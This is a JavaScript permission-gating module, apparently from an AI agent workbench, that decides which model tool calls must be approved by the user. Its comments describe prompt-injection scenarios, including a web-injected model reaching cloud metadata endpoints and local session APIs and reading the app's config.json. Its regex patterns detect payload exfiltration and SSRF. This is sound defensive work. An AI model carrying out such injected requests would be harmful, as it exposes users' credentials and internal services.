// 工具名容忍 serverId__ / mcp__server__ 前缀(Claude 引擎经 MCP 叫的是 mcp__ruyi__web_fetch)。
function webPayloadReason(toolName, input) {
  const bare = String(toolName == null ? '' : toolName).replace(/^.*__/, '');
  if (!input || typeof input !== 'object' || Array.isArray(input)) return '';
  if (bare.startsWith('tool_invoke_')) {   // 代叫的按真正要跑的那个工具判(02f):修前 tool_invoke_read {name:'web_fetch', …} 一声不问就发出去
    const target = unwrapToolInvokeCall({ name: bare, input });
    return target.name === bare ? '' : webPayloadReason(target.name, target.input);
  }
  if (WEB_PAYLOAD_QUERY_TOOLS.includes(bare)) {
    const q = webArgText(input.query);
    if (q.length > WEB_PAYLOAD_LIMITS.searchQueryChars) return 'search_query_long';
    if (q.split(/\s+/).some(webLooksEncoded)) return 'search_encoded_run';
    return '';
  }
  if (WEB_PAYLOAD_URL_TOOLS.includes(bare)) return webUrlPayloadReason(input.url);
  return '';
}
// 3.0 收口走查(第四波):http_request 指向回环 / 内网 / 链路本地(含 169.254.169.254 云元数据)时返回 'internal_target'。
// http_request 是「调本机 / 内网 API」用的,不做 SSRF 拦截(那是 web_fetch / http_download 的事);修前它在智能自动档只要不像载荷就
// 免确认,被网页注入的模型可以 GET 本机其它服务、元数据端点,乃至如意自己的会话接口(token-browser 对无 Origin 的回环请求免 token)。
// 判据:先用 WHATWG URL 规范化主机(0x7f.1 / 2130706433 / 0177.0.0.1 / ::ffff:7f00:1 都还原成标准写法),再交 04h 的本机 / 局域网判据。
// 3.2.1:只看得见写着的名字。名字解析到内网时,工具自己先拒一次并请模型带 internal:true 重发(12 httpRequestAddresses),这个标记在这里等同于内网地址;
// 另写一个 Host 头(名字与要去的地方不一致)同样要问;经 tool_invoke_* 代叫的按真正要跑的那个工具判(同 webPayloadReason)。
function httpRequestInternalTargetReason(toolName, input) {
  const bare = String(toolName == null ? '' : toolName).replace(/^.*__/, '');
  if (!input || typeof input !== 'object' || Array.isArray(input)) return '';
  if (bare.startsWith('tool_invoke_')) {
    const target = unwrapToolInvokeCall({ name: bare, input });
    return target.name === bare ? '' : httpRequestInternalTargetReason(target.name, target.input);
  }
  if (bare !== 'http_request') return '';
  if (input.internal) return 'internal_target';
  let host = '';
  try { host = new URL(String(input.url == null ? '' : input.url).trim()).host; } catch { return ''; }
  // Every spelling counts: of `Host` and `host` in one call Node sends the last one.
  const said = Object.entries(input.headers && typeof input.headers === 'object' ? input.headers : {}).filter(([name]) => name.trim().toLowerCase() === 'host');
  if (said.some(([, value]) => String(value).trim().toLowerCase() !== host)) return 'internal_target';
  return host && providerBaseIsLocalOrLan('http://' + host) ? 'internal_target' : '';
}
// 数据目录可以叫别的名字(RUYI_HOME、便携版、用户自己选的位置),06i 那张表按默认名认就全漏了:走查里 Get-Content <数据根>\config.json 一声不问就读了。
// 自定义名可能很普通(data),所以不能像默认名那样见名就算:要么前面跟着它真正的上一级(目录名、盘符、~、指到那里的环境变量),要么是 cd 进去,
// 要么紧接着就是 config.json。只按路径写法认,不碰盘;默认名不进这里,行为不变。
// 再加两种(与默认名同一套,06i OWN / CHILD):紧接着是如意自己的名字、通配或短名;整个文件夹加通配或递归。
// itself:整个文件夹被点名;place:路径里数据目录的写法,06i stewardDataRootReached 从它往下数(先进用户的文件夹再用 .. 退出来)。
let stewardDataRootMemo = { root: '', patterns: [], itself: null, place: '' };
function stewardDataRootPatterns(root = dataRoot()) {
  if (stewardDataRootMemo.root === root) return stewardDataRootMemo.patterns;
  const parts = String(root).split(/[\\/]+/).filter(Boolean), patterns = [];
  const name = parts.pop() || '', above = parts[parts.length - 1] || '';
  let itself = null, place = '';
  if (/^[a-z]:$/i.test(name)) patterns.push(new RegExp(`\\b${name}[\\\\/]{1,4}(?:config\\.json\\b|${STEWARD_DATAROOT_STATE}|${STEWARD_DATAROOT_CHILD})`, 'i')), place = `\\b${name}(?=[\\\\/])`;   // 数据目录就是盘符根
  else if (name && !['.ruyi-workbench', '.win-claude-workbench'].includes(name.toLowerCase())) {
    const word = (text, tail = '') => `(?<![\\p{L}\\p{N}_.-])${text.replace(/[\\^$.*+?()[\]{}|/]/g, '\\$&').replace(/ /g, '[\\\\^`]? ')}${tail}(?![\\p{L}\\p{N}_.-])`;
    const same = (a, b) => !!a && path.resolve(String(a)).toLowerCase() === path.resolve(b).toLowerCase(), dir = path.dirname(root);
    const drive = /^[a-z]:$/i.test(above);
    const parents = drive ? [above, `[\\\\/]${above[0]}(?=[\\\\/])`] : above ? [word(above)] : [];
    for (const [key, value] of Object.entries(process.env)) if (/^\w+$/.test(key) && path.isAbsolute(String(value)) && same(value, dir)) parents.push(word(key));
    if (same(os.homedir(), dir)) parents.push('~', word('HOME'), word('homedir'), word('USERPROFILE'));
    const leaf = word(name), parent = `(?:${parents.join('|') || '(?!)'})`;
    const join = STEWARD_DATAROOT_SEP;   // data\config.json、'data', 'config.json'
    const whole = parent + `(?!\\s)[\\\\/'"\\s,+()}%\\]]{1,12}` + word(name, '\\.?');   // Windows 不看文件夹名末尾的点
    const end = `(?=['"]?[\\\\/]{0,4}['"]?(?:[\\s;|&),\\]]|$))`;
    itself = new RegExp(whole + end, 'iu'); place = whole;
    for (const source of [
      whole + join + STEWARD_DATAROOT_CHILD,
      whole + end + `[^\\n]{0,160}?(?:[*?]|\\s-r(?:ec\\w*)?\\b|\\s/s\\b)`,
      parent + `[\\\\/'"\\s,+()}%\\]]{1,12}` + leaf + STEWARD_DATAROOT_TAIL,
      `\\b(?:cd|chdir|pushd|sl|(?:set|push)-location)\\s[^\\n;&|]{0,200}?` + leaf + STEWARD_DATAROOT_TAIL,
      leaf + join + 'config\\.json\\b',
      parent + '[^\\n]{0,160}?' + leaf + join + STEWARD_DATAROOT_STATE,
    ]) patterns.push(new RegExp(source, 'iu'));
  }
  stewardDataRootMemo = { root, patterns, itself, place };
  return patterns;
}
StewardHooks.dataRootOther = () => { stewardDataRootPatterns(); return stewardDataRootMemo; };
StewardHooks.dataRootPatterns = stewardDataRootPatterns;   // 用的人在 06i(stewardAutoAskSensitiveKind),它不引用 00-boot 的 path / os / dataRoot
StewardHooks.paidTool = name => RuyiHyperLink.paidTool(name);   // 同上:06i stewardPaidSubmissionReason 问的「这个组件工具要不要花钱」
// spoken:这一回合里有开口说的话(06i turnWasSpoken)。话会听错,所以按「删除」「发送」这样的按钮先问一次。
function nativeToolGate(mode, tier, toolName, input, resolve = null, spoken = false) {
  // v1.4.3: accept both 'bypass' (internal) and 'bypassPermissions' (CLI-native) as full-bypass
  if (mode === 'bypass' || mode === 'bypassPermissions') return 'allow';
  // 安全走查 S1:联网请求看起来带了载荷 → 除 bypass 以外所有档位(含 plan、read 档)先确认;走既有的权限请求,不另造一套。
  // 第三波(复核):载荷这一问只把本来的 allow 升成 ask,【不】把 block 放宽成 ask —— plan / dontAsk 档里本来就被挡的 exec / edit 工具(http_request / browser_open 等)带长网址仍是 block。
  const payloadAsk = toolName && webPayloadReason(toolName, input) ? 'ask' : 'allow';
  // 工作台自己的只读工具不花钱;外来的(名字带 __)和代叫的,就算归在 read 档也要看一眼。
  const paid = tier === 'read' && !/__|^tool_invoke_/.test(String(toolName || '')) ? '' : stewardPaidSubmissionReason(toolName, input, resolve);
  if (tier === 'read' && !paid) return payloadAsk;
  if (mode === 'plan' || mode === 'dontAsk') return 'block';
  // v1.4.3: 'auto' mode — AI risk-classifier decides. In the native engine we approximate:
  // allow edit-tier (low-risk, reversible) and prompt for exec-tier.
  // 新的付费生成(06i stewardPaidSubmissionReason)在 bypass 以外的放行档一律问人,哪怕它被归在 read 档;管家同样不代批(13l)。
  if (paid) return 'ask';
  if (mode === 'auto' && tier === 'edit') return payloadAsk;
  if (mode === 'acceptEdits' && tier === 'edit') return payloadAsk;
  if (mode === 'auto') {
    if (!toolName) return 'ask';                                    // 调用方没给名字 = 保守问
    // 2026-10:命令是拼出来 / 编码出来 / 求值出来的(强信号,06i stewardAutoAskIndirect)也停下来问 ——
    // 字面量判据看不穿它真正要跑什么。管家对这一类不代批(13l),只能用户亲自按。
    // 安全走查 S2:网络外发与读数据根密钥文件(06i stewardAutoAskSensitiveKind)同样停下来问;命令类工具才扫,编排类的任务描述文字不扫。
    // 第三波(复核 #4):摊平文本超出扫描窗口的(窗口之后没人看过)同样问 —— 见 06i stewardAutoAskScanIncomplete。
    return (payloadAsk === 'ask' || stewardToolPermanentlyExempt(toolName, input) || stewardAutoAskIndirect(input) || stewardAutoAskSensitiveKind(toolName, input) !== ''
      || spoken && stewardSpokenPress(toolName, input) || stewardAutoAskScanIncomplete(toolName, input) || httpRequestInternalTargetReason(toolName, input) !== '') ? 'ask' : 'allow';
  }
  return 'ask';
}
// 停着问人的时候线程改成了更严的档(只看不动),这一类已经不许做:之后点的「允许」不算。问的时候就不许做的(方案、退出计划)是另一回事,答了算数。
const blockedSinceAsked = (was, now, tier, toolName, input) => now !== was && nativeToolGate(now, tier, toolName, input) === 'block' && nativeToolGate(was, tier, toolName, input) !== 'block';
// v0.8-S4b B3: which tools produce a change that the checkpoint journal can undo? Exactly the journaled
// file mutations (file_write/file_edit/file_delete → create/modify/delete `before` snapshots). Everything
// else (exec, desktop, network) leaves no journal entry → not auto-revertible. The permission popup shows
// this at the DECISION moment (「✓ 此操作可一键撤销」/「⚠ 此操作无法自动撤销」) — an after-the-fact undo
// card can't reassure a user who was scared off before allowing. Kept as a small set so the UI needn't
// duplicate the tier table; the event carries the boolean directly.
// v1.1-W2 (T1): move/copy/zip/unzip/download 全部走 journalRecord 存 before 快照 → 可撤销，进 REVERTIBLE。
// 这里只按名字判「这类工具有没有快照」;权限窗上的那句承诺按【这一次】的目标文件判,见下面 toolCallCanUndo。
const REVERTIBLE_TOOLS = new Set(['file_write', 'file_edit', 'file_delete', 'file_move', 'file_copy', 'archive_zip', 'archive_unzip', 'http_download']);
function toolIsRevertible(toolName) {
  const n = String(toolName || '');
  if (REVERTIBLE_TOOLS.has(n)) return true;
  // v1.0.2-W1.5 把关补:bridged 写族(ACC write_docx/write_excel/write_pdf/write_file/delete_file)现已由
  // journalBridgedWrite 在分发前存 before 快照 → 权限弹窗的可撤销徽章与「本轮变更」卡(journal 驱动)对齐。
  // 与内建工具同保真度:名字级承诺(实际快照仍可能因越界/超限被跳过,届时该条在变更卡上回落为不可撤销)。
  // 3.1 复核第二轮:纯删除的桥接工具(ACC delete_file)不做这个名字级承诺。它在智能自动下正是因为「删数据」才停下来问的,
  // 用户在这一刻按的就是「能不能撤」—— 而 journalBridgedWrite 只给【工作夹里的普通文件】存快照:整个文件夹(shutil.rmtree)、
  // 工作夹外的目标(D:\Photos)、读不到字节的都不存,ACC 又是 os.remove 直接删、不进回收站。决定那一刻判不出会不会有快照
  // (要等分发时的工作区护栏与读盘),所以只在【确定】会有快照的时候才承诺 —— 对删除来说就是不承诺;真存下了快照,
  // 「本轮变更」卡(按 journal 画)照样给撤销按钮,少承诺不会让用户失去撤销,多承诺会让用户按着一句假话批准。
  const spec = Object.prototype.hasOwnProperty.call(BRIDGED_WRITE_PATH_ARGS, unprefixedBridgedName(n)) ? BRIDGED_WRITE_PATH_ARGS[unprefixedBridgedName(n)] : null;
  return !!spec && spec.op !== 'delete';
}
// What the question says ("✓ 此操作可一键撤销") is a promise about THIS call, not about the kind of tool. The checkpoint keeps
// the former content only up to JOURNAL_MAX_BEFORE_BYTES, so look at the files the call will replace, remove or move away.
// Yes only when every one of them is either new or small enough to keep; a folder, a place outside or anything unclear is a no.
// A no costs nothing: the change card still offers the undo when there turns out to be one.
async function toolCallCanUndo(toolName, input, ctx, review) {
  const name = String(toolName || ''), args = input && typeof input === 'object' ? input : {};
  if (!toolIsRevertible(name)) return false;
  const native = REVERTIBLE_TOOLS.has(name);
  const batchOnly = (name === 'file_move' || name === 'file_copy') && Array.isArray(args.items);
  const targets = native ? writeTargetsOfCall(name, args, batchOnly ? [] : ASK_PATH_ARGS[name]) : collectBridgedWriteTargets(name, args).map(target => target.path);
  // Every place must be known. Another connector may call it file_path or from/to: it runs, and no checkpoint is taken.
  const places = native ? 1 : (BRIDGED_WRITE_PATH_ARGS[unprefixedBridgedName(name)].multi || [name]).length;
  if (targets.length < places) { if (review && native) throw new Error('missing target'); return false; }
  // The guard comes before the look: a refused place (another computer's share) must not even be contacted.
  const look = async file => {
    const guard = native ? await guardFileToolPath(file, ctx, { tool: name, write: true }) : await guardWorkspacePath(file, ctx.session, ctx.config);
    if (!guard.ok) throw new Error('outside');
    review?.check();
    const target = native ? file : guard.absPath || file;
    const stat = await privacyLocalIo(target, false, () => fsp.lstat(target)).catch(error => { if (error.code !== 'ENOENT') throw error; return null; });
    review?.check();   // an answer is progress, too: the look ends when it stands still, and eight files answer one after the other
    return { stat, guarded: guard.absPath || file };
  };
  try {
    let kept = true, beforeBytes = 0;
    for (let at = 0; at < targets.length; at += 8) {
      review?.check();
      const batch = await Promise.allSettled(targets.slice(at, at + 8).map(async target => {
        const file = native ? await WriteBoundaryHooks.resolvePath(target, ctx) : target;
        review?.check();
        return { file, target, ...await look(file) };
      }));
      for (const [offset, result] of batch.entries()) {
        if (result.status === 'rejected') throw result.reason;
        const { file, target, stat, guarded } = result.value;
        if (review) await review.record(file, target, stat, at + offset, guarded);
        if (!stat || (name === 'archive_unzip' && stat.isDirectory() && !args.overwrite)) continue;
        if (stat.nlink > 1 && name !== 'file_move' && name !== 'file_delete') kept = false;
        if (!stat.isFile() || stat.size > JOURNAL_MAX_BEFORE_BYTES || (beforeBytes += stat.size) > JOURNAL_GLOBAL_MAX_BYTES) kept = false;
      }
    }
    // A connector's copy_file also takes a folder, and a copied folder has no checkpoint.
    return kept && (native || unprefixedBridgedName(name) !== 'copy_file' || (await look(args.source)).stat?.isFile() === true);
  } catch (error) { if (review) throw error; return false; }
}
// ── 第 123 波 M1 §3.2「无人值守的 ask」(37 号文;29 号文 §10 红线二)────────────────────────────
// 定时任务派出去的回合没人守着,120 s 的决定窗口对它毫无意义 —— 用户可能几小时后才回来。
// 于是调度器(13s)在派单前后【成对】写/清这张表,把这一条会话的「等多久」换成
// config.schedulerAskWaitMinutes(默认 30 分钟,钳 [1,240];测试旗 WCW_SCHEDULER_ASK_WAIT_MS 压到毫秒)。
//
// **只改「等多久」,不改「等到了怎么判」**(子集律):到时仍然走下面那条既有的
// runAutomaticInterventionDecision(action:'deny') —— 无人值守遇 ask 永远是拒,绝不自动放行。
// 这张表也【不】参与 nativeToolGate 的任何判定:它够不着 gate,只够得着 setTimeout 的那个数。
// 表是进程内的,重启即空;调度器在 finally 里删,所以一条被换过窗口的会话不会把这个值带到
// 用户后来手动发起的回合上。
const schedulerAskWaitSessions = new Map();   // sessionId -> ms(只由 13s 写)
function schedulerAskWaitOverrideMs(schedAskSessionId) {
  const ms = Number(schedulerAskWaitSessions.get(String(schedAskSessionId || '')));
  return Number.isFinite(ms) && ms > 0 ? ms : 0;
}
// 128f-⑪:「等多久」的唯一判据在 04 的 permissionWaitMs;定时任务这一格在这里填上(04 拼在前面,够不着本文件)。
PermissionWaitHooks.scheduler = schedulerAskWaitOverrideMs;

// Ask the UI to approve a native tool call — reuses the pendingPermissions + /api/permission/decision bridge.
// v0.8-S4b: the permission_request event now also carries `tier` (read|edit|exec) and `revertible` (bool)
// `revertible` is origin.canUndo, which the caller asks of toolCallCanUndo. Not handed over = no promise.
// so the popup can render a risk badge + a plain-language revertibility line without re-deriving them.
// 第27f波:pause = { enabled, ttlMs, onPause(requestId) } —— 无人值守回合的权限超时【存档暂停】。基础超时到点后不立即拒杀,
// 而是打检查点(onPause)+ 发 permission_paused 事件 + 把决定窗口延长到 ttlMs;窗口内仍可经 /api/permission/decision 决定,
// 到 ttlMs 无人应答则回落 deny(fail-closed)。entry.timer 在 Map 里被重赋为 TTL 定时器,故 clearPendingPermissions/decision 照常清对。
// Display only. Keep the actual permission, persistence and allow rules bound to the original tool.
function permissionDisplayTarget(name, input) {
  const target = unwrapToolInvokeCall({ name, input });
  return target.name !== name ? target : undefined;
}
// 停下来问的理由(删数据 / 关程序 …):判据只有 06i 那一份,弹窗与待决列表按机器键取两种语言的人话。没命中就没有这个字段。
function permissionExemptCategories(name, tier, input) {
  const target = unwrapToolInvokeCall({ name, input });
  const hits = stewardExemptHits(target.name, stewardExemptScanInput(tier, target.input)).hits, keys = hits.map(hit => hit.category).filter(Boolean);
  return keys.length ? { exemptCategories: [...new Set(keys)], ...(hits.some(hit => hit.by === 'structured_press') ? { onlyPerson: true } : {}) } : {};      // onlyPerson: the steward never answers this one, and the card says so
}
// 随包组件的【改】档工具只往组件自己的文件夹里写:弹窗据此用一句人话说清要做什么,也不再提示「无法自动撤销」。
// 认的是这一次真要去执行的那条路由(bridge),不是工具名 —— 用户自己的连接器可以叫 toolbox_voice,工具也叫 voice_generate。
// CLI 引擎(Claude Code / Kimi Code)自己起 MCP,只报一个名字,背后也可能是它自己设置里的同名服务:那一侧(13ae)不给这句话。
function permissionOwnFolder(bridge) {
  return !!bridge && bridge.bundled === true && TOOLBOX_TOOL_TIERS['bundled/' + bridge.toolbox]?.get(bridge.toolName) === 'edit';
}
// 弹窗要的、按这一次调用现算的事实(不落盘)。待决列表用问的那一刻记在内存登记簿上的 ownFolder、carriesData、alwaysAsk 与 job。
// carriesData:这一次的网址 / 查询带着大段数据。这一问不能用「这条线程里都允许」短路 —— 点过一次,之后每一条带数据的请求就都不问了
// (落盘的规则同理,见 12e runGatedCall 的 webPayloadReason)。
function permissionCardFacts(name, tier, input, bridge) {
  const reasons = permissionExemptCategories(name, tier, input), target = permissionDisplayTarget(name, input) || { name, input };
  return { ...reasons, ...PermissionWaitHooks.namedFiles(target.name, target.input, reasons), ...(permissionOwnFolder(bridge) ? { ownFolder: true } : {}), ...(webPayloadReason(name, input) ? { carriesData: true } : {}) };
}
// 用户把线程改成更宽的一档时,已经停在那儿等人的请求按新档位重判:这一档本来就不会问的,当场放行。修前新档位只管下一次调用 —— 用户说了
// 「改成智能自动」,线程还停在旧请求上等他再点一次(2026-12-22 真模型走查)。只会放行「新档位本来就放行」的,别的原样等着。
function settlePromptsAfterModeChange(sessionId) {
  for (const [requestId, entry] of pendingPermissions) {
    if (entry.sessionId !== sessionId || entry.commandApplying || typeof entry.stillAsks !== 'function') continue;
    let asks = true;
    try { asks = entry.stillAsks() !== false; } catch { /* 判不出就继续等人 */ }
    if (asks) continue;
    runAutomaticInterventionDecision({ missionId: sessionId, interventionId: requestId, source: 'permission_mode_change', decidedBy: 'user', who: 'earlier',
      idempotencyKey: `mode:${requestId}`, payload: { action: 'allow' } }, () => {
      if (pendingPermissions.get(requestId) !== entry || entry.commandApplying) return;
      pendingPermissions.delete(requestId); clearTimeout(entry.timer);
      entry.resolve({ behavior: 'allow' }, { how: 'mode' });
    });
  }
}
RUYI_EVENTS.subscribe((name, payload) => { if (name === 'session.permission_mode' && payload) setImmediate(settlePromptsAfterModeChange, String(payload.sessionId || '')); });
RUYI_EVENTS.subscribe(name => { if (name === 'config.written') for (const id of new Set([...pendingPermissions.values()].map(entry => entry.sessionId))) setImmediate(settlePromptsAfterModeChange, id); });   // 跟着全局默认的线程同理

function requestNativePermission(sessionId, toolName, input, onEvent, timeoutMs, tier, pause, origin = {}) {
  if (origin?.stopped?.()) return Promise.resolve({ behavior: 'deny', message: 'stopped' });
  const canUndo = !!origin && origin.canUndo === true;
  const stillAsks = origin && origin.stillAsks, bridge = origin && origin.bridge;   // bridge:这次调用真要走的那条桥接路由(没有 = 不是桥接工具)
  const alwaysAsk = !!origin && origin.alwaysAsk === true;   // 写到工作文件夹外面(03 cliWriteTarget):每一次都由人来答
  const job = origin && origin.job;   // what a component would really make (04k describe). In memory only, like the question itself: no prompt outlives a restart
  const owner = { owner: turnSettlers.get(sessionId) || null, ...origin }.owner;   // whoever asks may name another one, or none
  if (owner && owner.authority) assertSessionExecutionOwner(sessionId, owner);
  return PermissionWaitHooks.wait(sessionId, new Promise(resolve => {
    const requestId = makeId('perm'), facts = { ...permissionCardFacts(toolName, tier, input, bridge), consentMark: threadConsentMark(sessionId), ...(alwaysAsk ? { alwaysAsk: true } : {}), ...(job ? { job } : {}) };
    if (origin?.fileImpact) facts.fileImpact = origin.fileImpact;
    onEvent({ type: 'permission_request', requestId, toolName, input, displayTarget: permissionDisplayTarget(toolName, input), tier: tier || 'exec', revertible: canUndo, ...facts });
    registerIntervention(sessionId, 'permission', requestId, {
      toolName: String(toolName || ''), tier: tier || 'exec', revertible: canUndo,
      // Wave 81: persist the concrete scope shown by the classic prompt so a cross-session
      // decision never degrades into a context-free approval.
      input: input && typeof input === 'object' && !Array.isArray(input) ? input : {},
    });
    let settled = false;
    const settle = (decision, opts = {}) => {
      if (settled) return;
      settled = true;
      // 75b command-core callers persist the CAS terminal row themselves. Automatic timeout/teardown
      // callers omit this flag and keep the legacy self-settling behavior.
      if (opts.skipInterventionSettle !== true) {
        settleIntervention(sessionId, requestId, decision && decision.behavior === 'allow' ? 'allowed' : 'denied', { decidedBy: decision && decision.behavior === 'allow' ? 'user' : 'auto', note: decision && decision.message ? String(decision.message).slice(0, 500) : '' });
      }
      try { onEvent({ type: 'permission_decision', requestId, behavior: decision && decision.behavior === 'allow' ? 'allow' : 'deny', message: decision && decision.message }); } catch { /* stream gone */ }
      resolve(opts.how && decision && decision.behavior === 'allow' ? { ...decision, how: opts.how } : decision);   // how: who or what allowed it (13d)
    };
    // 128f-⑪:调用方传进来的 timeoutMs 已经是 permissionWaitMs 的结果(09);定时那一格在这里再认一次是双保险。
    const baseMs = schedulerAskWaitOverrideMs(sessionId) || promptWaitMs(timeoutMs);   // 0 = 不限时(04 promptWaitMs)
    // deadlineAt:13q 的 steward.deferred 要告诉用户「还等你多久」(存档暂停那一支延长后另算,见下)。
    const entry = { resolve: settle, sessionId, timer: null, deadlineAt: Date.now() + baseMs, stillAsks, ownFolder: facts.ownFolder === true, carriesData: facts.carriesData === true, alwaysAsk, canUndo: canUndo === true, job, fileImpact: facts.fileImpact,
      revalidateAuthority: owner && owner.authority ? () => revalidateSessionExecutionPermission(sessionId, owner) : null,
      assertAuthority: owner && owner.authority ? () => assertSessionExecutionOwner(sessionId, owner) : null };
    if (pause && pause.enabled) {
      entry.timer = setTimeout(() => {
        try { if (pause.onPause) pause.onPause(requestId); } catch { /* 检查点失败不阻断 */ }
        try { onEvent({ type: 'permission_paused', requestId, toolName, tier: tier || 'exec', ttlMs: pause.ttlMs }); } catch { /* stream gone */ }
        entry.deadlineAt = Date.now() + Math.max(60000, Number(pause.ttlMs) || 2700000);   // 128f-⑪:存档暂停把窗口延长了
        entry.timer = setTimeout(() => {
          const message = '权限已存档暂停但在时限内无人决定,已回落拒绝';
          runAutomaticInterventionDecision({
            missionId: sessionId, interventionId: requestId, source: 'timeout_permission', decidedBy: 'timeout',
            idempotencyKey: `timeout:${requestId}`, payload: { action: 'deny', message },
          }, () => {
            if (pendingPermissions.get(requestId) !== entry || entry.commandApplying) return;
            pendingPermissions.delete(requestId);
            settle({ behavior: 'deny', message, pausedTimeout: true });
          });
        }, Math.max(60000, Number(pause.ttlMs) || 2700000));
      }, baseMs);
    } else {
      entry.timer = setTimeout(() => {
        const message = 'permission prompt timed out';
        runAutomaticInterventionDecision({
          missionId: sessionId, interventionId: requestId, source: 'timeout_permission', decidedBy: 'timeout',
          idempotencyKey: `timeout:${requestId}`, payload: { action: 'deny', message },
        }, () => {
          if (pendingPermissions.get(requestId) !== entry || entry.commandApplying) return;
          pendingPermissions.delete(requestId);
          settle({ behavior: 'deny', message });
        });
      }, baseMs);
    }
    pendingPermissions.set(requestId, entry);
    if (owner && owner.authority) {
      try { assertSessionExecutionOwner(sessionId, owner); }
      catch {
        // The event callback can synchronously revoke/stop the owner before
        // this entry exists. Do not leave an orphaned prompt after that stop.
        clearTimeout(entry.timer); pendingPermissions.delete(requestId);
        settle({ behavior: 'deny', message: 'scheduler authority revoked' });
      }
    }
  }));
}

// What a call to a component would really make is worked out before anybody is asked (04k describe), without starting the component. It takes
// a few seconds at most. Without an answer by then, or after an error, the question is asked as it always was.
const CALL_FACTS_MS = 4000;
async function callFacts(bridge, input, ctx) {
  const late = Symbol('late'); let timer;
  const work = (async () => RuyiHyperLink.describe(bridge, input, ctx))().catch(() => null);
  const facts = await Promise.race([work, new Promise(resolve => { timer = setTimeout(resolve, CALL_FACTS_MS, late); })]);
  clearTimeout(timer);
  if (facts !== late) return facts;
  void work.then(row => row?.release?.());
  return null;
}
// Asks for one call, and the yes holds for what stood on the card: `agreed` goes along with the call, which sends exactly that or nothing (04k
// answerCall). Used by the main turn (09) and by helpers that may ask (08). Returns { refusal } for a step of a plan that is no longer valid,
// and then nobody was asked, { decision } for a no, or { args, agreed }.
//   target(args): { bridge, input } of the tool that really runs, also behind tool_invoke_*. ask(args, { bridge, job }): one question.
//   allowed(args): whether nobody has to be asked any more. The facts can take some seconds, and the mode may have become wider meanwhile.
//   change(args, edited): the arguments that somebody edited while saying yes. Nobody has seen on a card what those make, so they are
//   worked out and asked about again, unless they make the same.
async function askAboutCall(args, { target, ctx, ask, change, stopped = () => false, allowed = () => false }) {
  let before = null;
  for (;;) {
    const { bridge, input } = target(args), facts = bridge ? await callFacts(bridge, input, ctx) : null;
    try {
      if (facts?.refused) return { refusal: facts.refused };
      if (before && facts?.digest === before.digest) return { args, agreed: before };
      if (stopped()) return { decision: { behavior: 'deny', message: 'stopped' } };   // the turn ended meanwhile: nobody would answer any more
      if (!before && bridge && allowed(args)) return { args, agreed: { how: 'mode', ...(facts ? { digest: facts.digest } : {}) } };
      const reviewed = {}, decision = await ask(args, { bridge, job: facts?.job }, reviewed);
      if (!decision || decision.behavior !== 'allow') return { decision };
      // Without a card the journal does not say that there was one.
      const how = decision.how && decision.how !== 'card' ? decision.how : facts ? 'card' : '', agreed = { ...(how ? { how } : {}), ...(facts ? { digest: facts.digest } : {}) }, edited = decision.updatedInput;
      if (!edited || typeof edited !== 'object' || reviewed.files && require('node:util').isDeepStrictEqual(edited, args)) return { args, agreed: { ...agreed, ...reviewed } };
      args = change(args, edited);
      if (!facts) return { args, agreed };   // without a card the arguments themselves were what was shown and edited
      before = agreed;
    } finally { facts?.release?.(); }
  }
}
// What 09 and 08 hand to askAboutCall. name: the call as the model made it. bridge: its own route, none behind tool_invoke_*. ctx: what the call
// itself gets when it goes out. gateNow(args): what the permission mode says at this moment. put(args, origin) asks the question, and calls
// origin() for what belongs to it: a helper says first that somebody is waiting.
function callQuestion({ name, bridge, ctx, configNow = () => ctx.config, routeOf, gateNow, stopped, put }) {
  return {
    ctx, stopped,
    allowed: given => gateNow(given) === 'allow',
    target: given => {
      const inner = unwrapToolInvokeCall({ name, input: given });
      return { bridge: routeOf(inner.name), input: inner.input };
    },
    change: (given, edited) => typeof PrivacyGateway !== 'undefined' ? PrivacyGateway.updateExecutionInput(given, edited, name) : edited,
    ask: (given, facts, reviewed) => put(given, async () => {
      const target = unwrapToolInvokeCall({ name, input: given });
      const scope = { ...ctx, config: configNow(), stopped };
      const inspect = review => name !== target.name && !REVERTIBLE_TOOLS.has(target.name) ? false : toolCallCanUndo(target.name, target.input, scope, review);
      const alwaysAsk = !bridge && await nativeWriteAlwaysAsks(name, given, scope);
      const files = await PermissionWaitHooks.fileReview(target.name, target.input, scope, inspect, facts.bridge || bridge, reviewed);
      return { ...facts, stopped, alwaysAsk, ...files, canUndo: name === target.name && files.canUndo,
        stillAsks: () => gateNow(given) !== 'allow' };
    }),
  };
}
PermissionWaitHooks.cliFiles = async (name, input, ctx, reviewed) => {
  const displayTarget = unwrapToolInvokeCall({ name, input });
  if (!REVERTIBLE_TOOLS.has(displayTarget.name) && !['desktop_screenshot', 'acceptance_report'].includes(displayTarget.name)) return;
  const question = callQuestion({ name, ctx, stopped: ctx.stopped, put: (_, origin) => origin() });
  const { fileImpact, canUndo, alwaysAsk } = await question.ask(input, {}, reviewed);
  return { displayTarget, revertible: canUndo, alwaysAsk, ...(fileImpact ? { fileImpact } : {}) };
};
// What the model hears when the call does not go out. Nothing when it does.
function callNotAllowed(asked) {
  if (asked.refusal) return asked.refusal;   // this step of a plan is over: nobody was asked
  return asked.agreed ? undefined : { ok: false, error: (asked.decision && asked.decision.message) || 'denied by user' };
}

// v0.9-S5: does a first assistant message look like a PLAN? Tolerant: strip leading whitespace, then accept
// `PLAN:` (any case) or the Chinese 「计划:」/「计划：」. Returns true so the caller enters the plan pause; a
// non-matching first answer falls back to the legacy hard-block plan behavior (backward compatible).
function looksLikePlan(text) {
  const t = String(text || '').replace(/^\s+/, '');
  return /^plan\s*[:：]/i.test(t) || /^计划\s*[:：]/.test(t);
}
// v0.9-S5: emit a `plan` event and PAUSE the turn until the UI decides (or the timeout auto-rejects). Mirrors
// requestNativePermission but on the plan channel. Resolves { decision:'approve'|'reject', note? }. The
// timeout is REJECT (per spec: 超时=permissionTimeoutMs → 视为 reject). clearPendingPlans (abort/stop/turn-end)
// also settles the promise as reject so the awaiting loop can never hang.
function requestPlanApproval(sessionId, markdown, onEvent, timeoutMs, { signal } = {}) {
  if (signal?.aborted) return Promise.resolve({ decision: 'reject' });
  const answer = new Promise(resolve => {
    const cancel = () => clearPendingPlans(sessionId, 'turn stopped', planId);
    const planId = makeId('plan');
    onEvent({ type: 'plan', planId, markdown: String(markdown || '') });
    registerIntervention(sessionId, 'plan', planId, { planSummary: String(markdown || '').slice(0, 500) });
    let settled = false;
    const settle = (decision, opts = {}) => {
      if (settled) return;
      settled = true;
      signal?.removeEventListener('abort', cancel);
      if (opts.skipInterventionSettle !== true) {
